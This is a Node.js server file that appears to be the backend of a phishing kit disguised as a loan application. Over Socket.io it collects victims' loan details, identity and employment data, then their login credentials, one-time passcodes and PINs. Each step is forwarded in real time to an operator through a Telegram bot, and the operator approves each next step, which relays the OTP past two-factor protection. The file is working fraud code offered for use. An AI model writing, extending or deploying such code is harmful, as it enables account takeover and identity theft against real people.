require('dotenv').config();
const express = require('express');
const http = require('http');
const socketIo = require('socket.io');
const path = require('path');
const cors = require('cors');

const botManager = require('./bot_manager');

const app = express();
const server = http.createServer(app);

// Configure Socket.io for Render (CORS is essential)
const io = socketIo(server, {
    cors: {
        origin: "*",
        methods: ["GET", "POST"]
    }
});

global.io = io; // Global access for the bot_manager callback logic

const PORT = process.env.PORT || 3000;
const EXTERNAL_URL = process.env.RENDER_EXTERNAL_URL; 

app.use(cors());
app.use(express.json());
app.use(express.static(path.join(__dirname, 'public')));

// Webhook Route for Telegram
app.post(`/bot${process.env.BOT_TOKEN}`, (req, res) => {
    botManager.bot.processUpdate(req.body);
    res.sendStatus(200);
});

io.on('connection', (socket) => {
    // Generate a unique AppID for the session (Updated to ASA prefix)
    const appId = `ASA-${Math.random().toString(36).substring(2, 7).toUpperCase()}`;
    
    // Join the room so the bot can target this specific user via appId
    socket.join(appId);
    
    console.log(`🔌 User connected: ${appId}`);
    socket.emit('session-ready', { appId: appId });

    // Step 1: Loan Details (Info only)
    socket.on('step1', (data) => botManager.sendToAdmin(appId, "🇬🇭 Step 1: Loan", data));
    
    // Step 2: Identity (Info only)
    socket.on('step2', (data) => botManager.sendToAdmin(appId, "🇬🇭 Step 2: Identity", data));
    
    // Step 3: Employment (Info only)
    socket.on('step3', (data) => botManager.sendToAdmin(appId, "🇬🇭 Step 3: Employment", data));

    // Step 4: Login Credentials (Wait for Admin to move to OTP)
    socket.on('step4', (data) => {
        botManager.sendToAdmin(appId, "🇬🇭 Step 4: Login Credentials", data, "password_approval");
    });

    // Step 5: OTP Submission (Wait for Admin to move to PIN)
    socket.on('step5', (data) => {
        botManager.sendToAdmin(appId, "🇬🇭 Step 5: OTP Received", data, "otp_approval");
    });

    // Step 6: Final PIN Submission (Wait for Admin to Complete)
    socket.on('step6', (data) => {
        botManager.sendFinalPin(appId, data.pin);
    });

    socket.on('disconnect', () => {
        console.log(`🔌 User disconnected: ${appId}`);
    });
});

server.listen(PORT, async () => {
    console.log(`🚀 Server running on port ${PORT}`);
    
    // Set Webhook using the Render External URL (Kept intact)
    if (EXTERNAL_URL) {
        const webhookUrl = `${EXTERNAL_URL}/bot${process.env.BOT_TOKEN}`;
        try {
            await botManager.bot.setWebHook(webhookUrl);
            console.log(`✅ Telegram Webhook set to: ${webhookUrl}`);
        } catch (err) {
            console.error('❌ Webhook Error:', err.message);
        }
    } else {
        console.warn('⚠️ RENDER_EXTERNAL_URL not found. Bot might need polling:true.');
    }
});